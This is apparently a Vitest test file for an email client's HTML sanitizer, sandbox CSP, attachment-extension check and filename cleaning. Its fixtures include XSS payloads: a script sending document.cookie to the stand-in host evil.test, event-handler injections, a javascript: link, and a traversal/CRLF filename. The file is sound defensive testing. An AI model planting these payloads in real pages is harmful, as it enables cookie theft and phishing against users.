import { describe, expect, it } from 'vitest';
import {
  buildSandboxedEmailSrcDoc,
  hasRenderableEmailBody,
  isDangerousAttachmentFilename,
  isImageOnlyBlockedBody,
  plainTextToSafeHtml,
  sanitizeAttachmentFilename,
} from '@/lib/sanitize/mail-html';
import { sanitizeEmailHtmlServer } from '@/lib/server/sanitize-html';

describe('DOMPurify Email Sanitization & XSS Security Boundary', () => {
  it('strips <script>, inline event handlers, <iframe>, <svg onload>, and javascript: URLs', () => {
    const hostileHtml = `
      <div>
        <p onclick="stealCookies()">Hello SpaceY</p>
        <script>fetch("https://evil.test/steal?c=" + document.cookie)</script>
        <img src="x" onerror="alert('xss')" alt="bad" />
        <svg onload="alert('svg-xss')"><circle r="10"/></svg>
        <iframe src="https://evil.test/phish" srcdoc="<script>alert(1)</script>"></iframe>
        <a href="javascript:alert(1)">Evil Link</a>
        <a href="https://spacey.io/docs">Safe Link</a>
      </div>
    `;

    const res = sanitizeEmailHtmlServer(hostileHtml, { allowRemoteImages: false });

    expect(res.html).toContain('Hello SpaceY');
    expect(res.html).not.toMatch(/<script/i);
    expect(res.html).not.toMatch(/onerror/i);
    expect(res.html).not.toMatch(/onclick/i);
    expect(res.html).not.toMatch(/onload/i);
    expect(res.html).not.toMatch(/<svg/i);
    expect(res.html).not.toMatch(/<iframe/i);
    expect(res.html).not.toMatch(/javascript:/i);
    expect(res.html).toContain('href="https://spacey.io/docs"');
    expect(res.html).toContain('target="_blank"');
    expect(res.html).toContain('rel="noopener noreferrer nofollow"');
  });

  it('blocks remote tracking images and CSS background url(...) by default and allows them when opted in', () => {
    const trackingHtml = `
      <p>Weekly digest</p>
      <img src="https://tracker.example/open.gif?uid=42" width="1" height="1" />
      <img src="http://cdn.example/banner.png" srcset="https://cdn.example/banner@2x.png 2x" alt="Banner" />
      <div style="background-image: url('https://tracker.example/bg.png'); color: #141517;">Styled card</div>
    `;

    const blocked = sanitizeEmailHtmlServer(trackingHtml, { allowRemoteImages: false });
    expect(blocked.blockedRemoteImageCount).toBe(3);
    expect(blocked.totalRemoteImageCount).toBe(3);
    expect(blocked.html).not.toContain('https://tracker.example/open.gif');
    expect(blocked.html).not.toContain('http://cdn.example/banner.png');
    expect(blocked.html).not.toContain('https://tracker.example/bg.png');
    expect(blocked.html).toContain('data-spacey-blocked-img="1"');

    const allowed = sanitizeEmailHtmlServer(trackingHtml, { allowRemoteImages: true });
    expect(allowed.blockedRemoteImageCount).toBe(0);
    expect(allowed.totalRemoteImageCount).toBe(3);
    expect(allowed.html).toContain('https://tracker.example/open.gif?uid=42');
    expect(allowed.html).toContain('referrerpolicy="no-referrer"');
    expect(allowed.html).toContain('https://tracker.example/bg.png');
  });

  it('generates sandboxed iframe srcdoc with strict CSP toggling remote img-src', () => {
    const blockedDoc = buildSandboxedEmailSrcDoc({
      sanitizedHtml: '<p>Safe content</p>',
      theme: 'light',
      allowRemoteImages: false,
    });
    expect(blockedDoc).toContain("default-src 'none'; img-src data: cid:;");
    expect(blockedDoc).toContain('<meta name="referrer" content="no-referrer" />');

    const allowedDoc = buildSandboxedEmailSrcDoc({
      sanitizedHtml: '<p>Safe content</p>',
      theme: 'dark',
      allowRemoteImages: true,
    });
    expect(allowedDoc).toContain("default-src 'none'; img-src data: cid: https: http:;");
  });

  it('flags dangerous attachment extensions and neutralizes header injection in filenames', () => {
    expect(isDangerousAttachmentFilename('invoice.pdf')).toBe(false);
    expect(isDangerousAttachmentFilename('photo.png')).toBe(false);
    expect(isDangerousAttachmentFilename('payload.exe')).toBe(true);
    expect(isDangerousAttachmentFilename('helper.js')).toBe(true);
    expect(isDangerousAttachmentFilename('phish.html')).toBe(true);
    expect(isDangerousAttachmentFilename('install.ps1')).toBe(true);

    const safe = sanitizeAttachmentFilename('../../evil\r\n"name.txt');
    expect(safe).not.toContain('\r');
    expect(safe).not.toContain('\n');
    expect(safe).not.toContain('"');
    expect(safe).not.toContain('/');
  });

  it('returns empty string for empty plainText, preserves data-spacey-blocked-img across passes, and detects empty/image-only bodies', () => {
    expect(plainTextToSafeHtml('')).toBe('');
    expect(plainTextToSafeHtml('   \n\t  ')).toBe('');
    expect(hasRenderableEmailBody('')).toBe(false);
    expect(hasRenderableEmailBody('<pre style="margin:0;"></pre>')).toBe(false);
    expect(hasRenderableEmailBody('<div>&nbsp;</div>')).toBe(false);
    expect(hasRenderableEmailBody('<p>Hello</p>')).toBe(true);

    const imageOnly = '<img src="https://cdn.example/flyer.png" data-evil="1" />';
    const firstPass = sanitizeEmailHtmlServer(imageOnly, { allowRemoteImages: false });
    expect(firstPass.blockedRemoteImageCount).toBe(1);
    expect(firstPass.html).toContain('data-spacey-blocked-img="1"');
    expect(firstPass.html).not.toContain('data-evil');

    // Second sanitization pass (mirroring client defense-in-depth) preserves blocked marker and count
    const secondPass = sanitizeEmailHtmlServer(firstPass.html, { allowRemoteImages: false });
    expect(secondPass.blockedRemoteImageCount).toBe(1);
    expect(secondPass.html).toContain('data-spacey-blocked-img="1"');
    expect(hasRenderableEmailBody(secondPass.html)).toBe(true);
    expect(isImageOnlyBlockedBody(secondPass.html, secondPass.blockedRemoteImageCount)).toBe(true);
  });
});
